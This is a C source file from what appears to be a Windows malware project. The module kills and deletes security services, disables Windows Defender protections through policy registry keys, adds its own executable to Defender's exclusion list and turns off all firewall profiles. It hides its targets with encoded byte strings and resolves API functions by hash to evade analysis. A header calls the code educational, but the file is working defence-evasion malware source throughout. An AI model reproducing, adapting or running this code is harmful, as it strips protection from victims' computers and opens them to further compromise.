/*Author: Jahanzaib Ashraf Mir
Kashmir
CSE GRAD W/S in Cybersecurity
Malware Researcher | Cybersecurity Engineer | Hacker
Copyright © 2026. All Rights Reserved.

This educational script and software is designed
strictly for academic research and defensive analysis.
No part of this script may be reproduced, published, distributed, modified,
sold, rebranded, or executed on any unauthorized systems, networks, or servers,
by any means or in any form, without prior written permission of the copyright owner.

Unauthorized use, deployment, or duplication is strictly prohibited and may result
in severe legal action under applicable copyright and computer crime statutes.

THIS SOFTWARE IS PROVIDED "AS IS" FOR EDUCATIONAL PURPOSES ONLY.
The author assumes zero liability and no responsibility for any misuse, damage,
data loss, or illegal activity resulting from the execution of this code.
Execution against non-consenting target systems is strictly illegal.*/

#include "security.h"
#include "misery_config.h"
#include "ncrypt/resolver.h"
#include "ncrypt/strenc.h"
#include <winsvc.h>
#include <string.h>


typedef SC_HANDLE (WINAPI *tOpenSCManagerA)(LPCSTR, LPCSTR, DWORD);
typedef SC_HANDLE (WINAPI *tOpenServiceA)(SC_HANDLE, LPCSTR, DWORD);
typedef BOOL      (WINAPI *tControlService)(SC_HANDLE, DWORD, LPSERVICE_STATUS);
typedef BOOL      (WINAPI *tChangeServiceConfigA)(
    SC_HANDLE, DWORD, DWORD, DWORD, LPCSTR, LPCSTR,
    LPDWORD, LPCSTR, LPCSTR, LPCSTR, LPCSTR);
typedef BOOL      (WINAPI *tDeleteService)(SC_HANDLE);
typedef BOOL      (WINAPI *tCloseServiceHandle)(SC_HANDLE);


typedef LONG (WINAPI *tRegCreateKeyExA)(
    HKEY, LPCSTR, DWORD, LPSTR, DWORD, REGSAM,
    LPSECURITY_ATTRIBUTES, PHKEY, LPDWORD);
typedef LONG (WINAPI *tRegSetValueExA)(
    HKEY, LPCSTR, DWORD, DWORD, const BYTE*, DWORD);
typedef LONG (WINAPI *tRegOpenKeyExA)(
    HKEY, LPCSTR, DWORD, REGSAM, PHKEY);
typedef LONG (WINAPI *tRegCloseKey)(HKEY);

/* kernel32 */
typedef DWORD (WINAPI *tGetModuleFileNameA)(HMODULE, LPSTR, DWORD);


static FARPROC ScResolveSvc(DWORD funcHash) {
    FARPROC p = RslrResolve(H_MOD_ADVAPI32, funcHash);
    if (!p) p = RslrResolve(H_MOD_SECHOST, funcHash);
    return p;
}

static FARPROC ScResolveReg(DWORD funcHash) {
    FARPROC p = RslrResolve(H_MOD_ADVAPI32, funcHash);
    if (!p) p = RslrResolve(H_MOD_KERNELBASE, funcHash);
    return p;
}

static FARPROC ScResolveK32(DWORD funcHash) {
    FARPROC p = RslrResolve(H_MOD_KERNEL32, funcHash);
    if (!p) p = RslrResolve(H_MOD_KERNELBASE, funcHash);
    return p;
}

static int   g_security_last_error = 0;
static DWORD g_services_killed     = 0;


static const BYTE se_svc0[] = { 0xF0, 0x52, 0xAC, 0x1C, 0xC2, 0x5D, 0xA7, 0x36, 0xC3 };
static const BYTE se_svc1[] = { 0xF4, 0x5E, 0xA1, 0x2D, 0xD5, 0x52, 0xB6, 0x21, 0xEF, 0x5E, 0xA3, 0x34, 0xD3, 0x53, 0x91, 0x3D, 0xD5, 0x4D, 0xAB, 0x3B, 0xC2 };
static const BYTE se_svc2[] = { 0xF0, 0x5F, 0x8C, 0x31, 0xD4, 0x68, 0xB4, 0x3B };
static const BYTE se_svc3[] = { 0xF4, 0x5E, 0xAC, 0x2B, 0xC2 };
static const BYTE se_svc4[] = { 0xF0, 0x5F, 0x80, 0x37, 0xC8, 0x4F };
static const BYTE se_svc5[] = { 0xF0, 0x5F, 0x84, 0x31, 0xCB, 0x4F, 0xA7, 0x2A };
static const BYTE se_svc6[] = { 0xEA, 0x48, 0x8F, 0x28, 0xE2, 0x55, 0xA5 };
static const BYTE se_svc7[] = { 0xE9, 0x52, 0xB1, 0x0B, 0xD5, 0x4D };
static const BYTE se_svc8[] = { 0xEA, 0x4B, 0x89, 0x2B, 0xCB, 0x7F, 0xB0, 0x2E };
static const BYTE se_svc9[] = { 0xD0, 0x48, 0xA1, 0x2B, 0xD1, 0x58 };
static const BYTE se_svc10[] = { 0xD0, 0x4E, 0xA3, 0x2D, 0xD4, 0x5E, 0xB0, 0x2E };
static const BYTE se_svc11[] = { 0xC4, 0x58, 0xAF, 0x3D, 0xDF, 0x5E, 0xA1 };

static const BYTE se_defpol[] = { 0xF4, 0x74, 0x84, 0x0C, 0xF0, 0x7A, 0x90, 0x1D, 0xFB, 0x6B, 0xAD, 0x34, 0xCE, 0x58, 0xAB, 0x3D, 0xD4, 0x67, 0x8F, 0x31, 0xC4, 0x49, 0xAD, 0x2B, 0xC8, 0x5D, 0xB6, 0x04, 0xF0, 0x52, 0xAC, 0x3C, 0xC8, 0x4C, 0xB1, 0x78, 0xE3, 0x5E, 0xA4, 0x3D, 0xC9, 0x5F, 0xA7, 0x2A };
static const BYTE se_defrtp[] = { 0xF4, 0x74, 0x84, 0x0C, 0xF0, 0x7A, 0x90, 0x1D, 0xFB, 0x6B, 0xAD, 0x34, 0xCE, 0x58, 0xAB, 0x3D, 0xD4, 0x67, 0x8F, 0x31, 0xC4, 0x49, 0xAD, 0x2B, 0xC8, 0x5D, 0xB6, 0x04, 0xF0, 0x52, 0xAC, 0x3C, 0xC8, 0x4C, 0xB1, 0x78, 0xE3, 0x5E, 0xA4, 0x3D, 0xC9, 0x5F, 0xA7, 0x2A, 0xFB, 0x69, 0xA7, 0x39, 0xCB, 0x16, 0x96, 0x31, 0xCA, 0x5E, 0xE2, 0x08, 0xD5, 0x54, 0xB6, 0x3D, 0xC4, 0x4F, 0xAB, 0x37, 0xC9 };
static const BYTE se_defexc[] = { 0xF4, 0x74, 0x84, 0x0C, 0xF0, 0x7A, 0x90, 0x1D, 0xFB, 0x6B, 0xAD, 0x34, 0xCE, 0x58, 0xAB, 0x3D, 0xD4, 0x67, 0x8F, 0x31, 0xC4, 0x49, 0xAD, 0x2B, 0xC8, 0x5D, 0xB6, 0x04, 0xF0, 0x52, 0xAC, 0x3C, 0xC8, 0x4C, 0xB1, 0x78, 0xE3, 0x5E, 0xA4, 0x3D, 0xC9, 0x5F, 0xA7, 0x2A, 0xFB, 0x7E, 0xBA, 0x3B, 0xCB, 0x4E, 0xB1, 0x31, 0xC8, 0x55, 0xB1, 0x04, 0xF7, 0x49, 0xAD, 0x3B, 0xC2, 0x48, 0xB1, 0x3D, 0xD4 };

static const BYTE se_disas[] = { 0xE3, 0x52, 0xB1, 0x39, 0xC5, 0x57, 0xA7, 0x19, 0xC9, 0x4F, 0xAB, 0x0B, 0xD7, 0x42, 0xB5, 0x39, 0xD5, 0x5E };
static const BYTE se_disrt[] = { 0xE3, 0x52, 0xB1, 0x39, 0xC5, 0x57, 0xA7, 0x0A, 0xC2, 0x5A, 0xAE, 0x2C, 0xCE, 0x56, 0xA7, 0x15, 0xC8, 0x55, 0xAB, 0x2C, 0xC8, 0x49, 0xAB, 0x36, 0xC0 };
static const BYTE se_disbm[] = { 0xE3, 0x52, 0xB1, 0x39, 0xC5, 0x57, 0xA7, 0x1A, 0xC2, 0x53, 0xA3, 0x2E, 0xCE, 0x54, 0xB0, 0x15, 0xC8, 0x55, 0xAB, 0x2C, 0xC8, 0x49, 0xAB, 0x36, 0xC0 };
static const BYTE se_disscan[] = { 0xE3, 0x52, 0xB1, 0x39, 0xC5, 0x57, 0xA7, 0x0B, 0xC4, 0x5A, 0xAC, 0x17, 0xC9, 0x69, 0xA7, 0x39, 0xCB, 0x4F, 0xAB, 0x35, 0xC2, 0x7E, 0xAC, 0x39, 0xC5, 0x57, 0xA7 };
static const BYTE se_disoap[] = { 0xE3, 0x52, 0xB1, 0x39, 0xC5, 0x57, 0xA7, 0x17, 0xC9, 0x7A, 0xA1, 0x3B, 0xC2, 0x48, 0xB1, 0x08, 0xD5, 0x54, 0xB6, 0x3D, 0xC4, 0x4F, 0xAB, 0x37, 0xC9 };
static const BYTE se_disioav[] = { 0xE3, 0x52, 0xB1, 0x39, 0xC5, 0x57, 0xA7, 0x11, 0xE8, 0x7A, 0x94, 0x08, 0xD5, 0x54, 0xB6, 0x3D, 0xC4, 0x4F, 0xAB, 0x37, 0xC9 };
static const BYTE se_excl[] = { 0xEA, 0x52, 0xB1, 0x3D, 0xD5, 0x42, 0x87, 0x20, 0xC4, 0x57, 0xB7, 0x3C, 0xC2 };
static const BYTE se_enfw[] = { 0xE2, 0x55, 0xA3, 0x3A, 0xCB, 0x5E, 0x84, 0x31, 0xD5, 0x5E, 0xB5, 0x39, 0xCB, 0x57 };
static const BYTE se_noexc[] = { 0xE3, 0x54, 0x8C, 0x37, 0xD3, 0x7A, 0xAE, 0x34, 0xC8, 0x4C, 0x87, 0x20, 0xC4, 0x5E, 0xB2, 0x2C, 0xCE, 0x54, 0xAC, 0x2B };

static const BYTE se_fwstd[] = { 0xF4, 0x62, 0x91, 0x0C, 0xE2, 0x76, 0x9E, 0x1B, 0xD2, 0x49, 0xB0, 0x3D, 0xC9, 0x4F, 0x81, 0x37, 0xC9, 0x4F, 0xB0, 0x37, 0xCB, 0x68, 0xA7, 0x2C, 0xFB, 0x68, 0xA7, 0x2A, 0xD1, 0x52, 0xA1, 0x3D, 0xD4, 0x67, 0x91, 0x30, 0xC6, 0x49, 0xA7, 0x3C, 0xE6, 0x58, 0xA1, 0x3D, 0xD4, 0x48, 0x9E, 0x08, 0xC6, 0x49, 0xA3, 0x35, 0xC2, 0x4F, 0xA7, 0x2A, 0xD4, 0x67, 0x84, 0x31, 0xD5, 0x5E, 0xB5, 0x39, 0xCB, 0x57, 0x92, 0x37, 0xCB, 0x52, 0xA1, 0x21, 0xFB, 0x68, 0xB6, 0x39, 0xC9, 0x5F, 0xA3, 0x2A, 0xC3, 0x6B, 0xB0, 0x37, 0xC1, 0x52, 0xAE, 0x3D };
static const BYTE se_fwdom[] = { 0xF4, 0x62, 0x91, 0x0C, 0xE2, 0x76, 0x9E, 0x1B, 0xD2, 0x49, 0xB0, 0x3D, 0xC9, 0x4F, 0x81, 0x37, 0xC9, 0x4F, 0xB0, 0x37, 0xCB, 0x68, 0xA7, 0x2C, 0xFB, 0x68, 0xA7, 0x2A, 0xD1, 0x52, 0xA1, 0x3D, 0xD4, 0x67, 0x91, 0x30, 0xC6, 0x49, 0xA7, 0x3C, 0xE6, 0x58, 0xA1, 0x3D, 0xD4, 0x48, 0x9E, 0x08, 0xC6, 0x49, 0xA3, 0x35, 0xC2, 0x4F, 0xA7, 0x2A, 0xD4, 0x67, 0x84, 0x31, 0xD5, 0x5E, 0xB5, 0x39, 0xCB, 0x57, 0x92, 0x37, 0xCB, 0x52, 0xA1, 0x21, 0xFB, 0x7F, 0xAD, 0x35, 0xC6, 0x52, 0xAC, 0x08, 0xD5, 0x54, 0xA4, 0x31, 0xCB, 0x5E };
static const BYTE se_fwpub[] = { 0xF4, 0x62, 0x91, 0x0C, 0xE2, 0x76, 0x9E, 0x1B, 0xD2, 0x49, 0xB0, 0x3D, 0xC9, 0x4F, 0x81, 0x37, 0xC9, 0x4F, 0xB0, 0x37, 0xCB, 0x68, 0xA7, 0x2C, 0xFB, 0x68, 0xA7, 0x2A, 0xD1, 0x52, 0xA1, 0x3D, 0xD4, 0x67, 0x91, 0x30, 0xC6, 0x49, 0xA7, 0x3C, 0xE6, 0x58, 0xA1, 0x3D, 0xD4, 0x48, 0x9E, 0x08, 0xC6, 0x49, 0xA3, 0x35, 0xC2, 0x4F, 0xA7, 0x2A, 0xD4, 0x67, 0x84, 0x31, 0xD5, 0x5E, 0xB5, 0x39, 0xCB, 0x57, 0x92, 0x37, 0xCB, 0x52, 0xA1, 0x21, 0xFB, 0x6B, 0xB7, 0x3A, 0xCB, 0x52, 0xA1, 0x08, 0xD5, 0x54, 0xA4, 0x31, 0xCB, 0x5E };


bool SecurityManageService(const char *svcName, bool stop_and_delete) {
    if (!svcName) return false;

    tOpenSCManagerA       pOpenSCM   = (tOpenSCManagerA)(void *)ScResolveSvc(H_FN_OPENSCMANAGERA);
    tOpenServiceA         pOpenSvc   = (tOpenServiceA)(void *)ScResolveSvc(H_FN_OPENSERVICEA);
    tControlService       pCtlSvc    = (tControlService)(void *)ScResolveSvc(H_FN_CONTROLSERVICE);
    tChangeServiceConfigA pChgCfg    = (tChangeServiceConfigA)(void *)ScResolveSvc(H_FN_CHANGESERVICECONFIGA);
    tDeleteService        pDelSvc    = (tDeleteService)(void *)ScResolveSvc(H_FN_DELETESERVICE);
    tCloseServiceHandle   pCloseSvc  = (tCloseServiceHandle)(void *)ScResolveSvc(H_FN_CLOSESERVICEHANDLE);

    if (!pOpenSCM || !pOpenSvc || !pCtlSvc || !pChgCfg || !pDelSvc || !pCloseSvc) {
        MiseryLog(MISERY_LOG_WARN, "SecurityManageService: Failed to resolve service functions");
        return false;
    }

    SC_HANDLE hSCM = pOpenSCM(NULL, NULL, SC_MANAGER_CONNECT);
    if (!hSCM) {
        g_security_last_error = GetLastError();
        MiseryLog(MISERY_LOG_WARN, "SecurityManageService: Failed to open SCM (err: %d)",
                  g_security_last_error);
        return false;
    }

    SC_HANDLE hSvc = pOpenSvc(hSCM, svcName,
                               SERVICE_STOP | SERVICE_QUERY_STATUS |
                               SERVICE_CHANGE_CONFIG | DELETE);
    if (!hSvc) {
        g_security_last_error = GetLastError();
        pCloseSvc(hSCM);
        return false;
    }

    if (stop_and_delete) {
        SERVICE_STATUS ss = {0};
        if (pCtlSvc(hSvc, SERVICE_CONTROL_STOP, &ss))
            MiseryLog(MISERY_LOG_INFO, "SecurityManageService: Stopped [%s]", svcName);

        if (pChgCfg(hSvc, SERVICE_NO_CHANGE, SERVICE_DISABLED,
                    SERVICE_NO_CHANGE, NULL, NULL, NULL, NULL,
                    NULL, NULL, NULL))
            MiseryLog(MISERY_LOG_INFO, "SecurityManageService: Disabled [%s]", svcName);

        if (pDelSvc(hSvc)) {
            MiseryLog(MISERY_LOG_INFO, "SecurityManageService: Deleted [%s]", svcName);
            g_services_killed++;
        }
    }

    pCloseSvc(hSvc);
    pCloseSvc(hSCM);
    return true;
}


bool SecurityDisableDefender(void) {
    tRegCreateKeyExA  pRegCreate = (tRegCreateKeyExA)(void *)ScResolveReg(H_FN_REGCREATEKEYEXA);
    tRegSetValueExA   pRegSet    = (tRegSetValueExA)(void *)ScResolveReg(H_FN_REGSETVALUEEXA);
    tRegCloseKey      pRegClose  = (tRegCloseKey)(void *)ScResolveReg(H_FN_REGCLOSEKEY);
    tGetModuleFileNameA pGetModFn = (tGetModuleFileNameA)(void *)ScResolveK32(H_FN_GETMODULEFILENAMEA);

    if (!pRegCreate || !pRegSet || !pRegClose || !pGetModFn) {
        MiseryLog(MISERY_LOG_WARN, "SecurityDisableDefender: Failed to resolve registry functions");
        return false;
    }

    HKEY hk = NULL;
    DWORD val = 1;
    DWORD dwDisp;
    char rp[128];
    char vn[32];

    MiseryLog(MISERY_LOG_INFO, "SecurityDisableDefender: Starting Defender disable");

    SeDec(rp, se_defpol, sizeof(se_defpol));
    SeDec(vn, se_disas, sizeof(se_disas));
    if (pRegCreate(HKEY_LOCAL_MACHINE, rp,
        0, NULL, 0, KEY_SET_VALUE, NULL, &hk, &dwDisp) == ERROR_SUCCESS) {
        pRegSet(hk, vn, 0, REG_DWORD, (BYTE*)&val, sizeof(val));
        pRegClose(hk);
        MiseryLog(MISERY_LOG_INFO, "SecurityDisableDefender: Set DisableAntiSpyware");
    }
    SecureZeroMemory(rp, sizeof(rp));
    SecureZeroMemory(vn, sizeof(vn));

    SeDec(rp, se_defrtp, sizeof(se_defrtp));
    if (pRegCreate(HKEY_LOCAL_MACHINE, rp,
        0, NULL, 0, KEY_SET_VALUE, NULL, &hk, &dwDisp) == ERROR_SUCCESS) {
        SeDec(vn, se_disrt, sizeof(se_disrt));
        pRegSet(hk, vn, 0, REG_DWORD, (BYTE*)&val, sizeof(val));
        SeDec(vn, se_disbm, sizeof(se_disbm));
        pRegSet(hk, vn, 0, REG_DWORD, (BYTE*)&val, sizeof(val));
        SeDec(vn, se_disscan, sizeof(se_disscan));
        pRegSet(hk, vn, 0, REG_DWORD, (BYTE*)&val, sizeof(val));
        SeDec(vn, se_disoap, sizeof(se_disoap));
        pRegSet(hk, vn, 0, REG_DWORD, (BYTE*)&val, sizeof(val));
        SeDec(vn, se_disioav, sizeof(se_disioav));
        pRegSet(hk, vn, 0, REG_DWORD, (BYTE*)&val, sizeof(val));
        SecureZeroMemory(vn, sizeof(vn));
        pRegClose(hk);
        MiseryLog(MISERY_LOG_INFO, "SecurityDisableDefender: Disabled real-time protections");
    }
    SecureZeroMemory(rp, sizeof(rp));

    char exePath[MAX_PATH];
    pGetModFn(NULL, exePath, MAX_PATH);
    SeDec(rp, se_defexc, sizeof(se_defexc));
    SeDec(vn, se_excl, sizeof(se_excl));
    if (pRegCreate(HKEY_LOCAL_MACHINE, rp,
        0, NULL, 0, KEY_SET_VALUE, NULL, &hk, &dwDisp) == ERROR_SUCCESS) {
        pRegSet(hk, vn, 0, REG_SZ, (BYTE*)exePath, strlen(exePath) + 1);
        pRegClose(hk);
        MiseryLog(MISERY_LOG_INFO, "SecurityDisableDefender: Added process to exclusion list");
    }
    SecureZeroMemory(rp, sizeof(rp));
    SecureZeroMemory(vn, sizeof(vn));

    return true;
}


bool SecurityKillSecurityServices(void) {
    static const struct { const BYTE *enc; BYTE len; } svcs[] = {
        { se_svc0,  sizeof(se_svc0)  },
        { se_svc1,  sizeof(se_svc1)  },
        { se_svc2,  sizeof(se_svc2)  },
        { se_svc3,  sizeof(se_svc3)  },
        { se_svc4,  sizeof(se_svc4)  },
        { se_svc5,  sizeof(se_svc5)  },
        { se_svc6,  sizeof(se_svc6)  },
        { se_svc7,  sizeof(se_svc7)  },
        { se_svc8,  sizeof(se_svc8)  },
        { se_svc9,  sizeof(se_svc9)  },
        { se_svc10, sizeof(se_svc10) },
        { se_svc11, sizeof(se_svc11) },
    };

    MiseryLog(MISERY_LOG_INFO, "SecurityKillSecurityServices: Starting security service termination");

    for (int i = 0; i < (int)(sizeof(svcs) / sizeof(svcs[0])); i++) {
        char buf[64];
        SeDec(buf, svcs[i].enc, svcs[i].len);
        SecurityManageService(buf, true);
        SecureZeroMemory(buf, sizeof(buf));
    }

    MiseryLog(MISERY_LOG_INFO, "SecurityKillSecurityServices: Terminated %lu services", g_services_killed);
    return true;
}


bool SecurityDisableFirewall(void) {
    tRegOpenKeyExA  pRegOpen  = (tRegOpenKeyExA)(void *)ScResolveReg(H_FN_REGOPENKEYEXA);
    tRegSetValueExA pRegSet   = (tRegSetValueExA)(void *)ScResolveReg(H_FN_REGSETVALUEEXA);
    tRegCloseKey    pRegClose = (tRegCloseKey)(void *)ScResolveReg(H_FN_REGCLOSEKEY);

    if (!pRegOpen || !pRegSet || !pRegClose) {
        MiseryLog(MISERY_LOG_WARN, "SecurityDisableFirewall: Failed to resolve registry functions");
        return false;
    }

    HKEY hk = NULL;
    DWORD val0 = 0;

    static const struct { const BYTE *enc; BYTE len; } fwPaths[] = {
        { se_fwstd, sizeof(se_fwstd) },
        { se_fwdom, sizeof(se_fwdom) },
        { se_fwpub, sizeof(se_fwpub) },
    };

    char vn1[16], vn2[24];
    SeDec(vn1, se_enfw, sizeof(se_enfw));
    SeDec(vn2, se_noexc, sizeof(se_noexc));

    MiseryLog(MISERY_LOG_INFO, "SecurityDisableFirewall: Disabling Windows Firewall");

    for (int i = 0; i < 3; i++) {
        char rp[128];
        SeDec(rp, fwPaths[i].enc, fwPaths[i].len);
        if (pRegOpen(HKEY_LOCAL_MACHINE, rp, 0, KEY_SET_VALUE, &hk) == ERROR_SUCCESS) {
            pRegSet(hk, vn1, 0, REG_DWORD, (BYTE*)&val0, sizeof(val0));
            pRegSet(hk, vn2, 0, REG_DWORD, (BYTE*)&val0, sizeof(val0));
            pRegClose(hk);
        }
        SecureZeroMemory(rp, sizeof(rp));
    }

    SecureZeroMemory(vn1, sizeof(vn1));
    SecureZeroMemory(vn2, sizeof(vn2));

    MiseryLog(MISERY_LOG_INFO, "SecurityDisableFirewall: Firewall profiles disabled");
    return true;
}
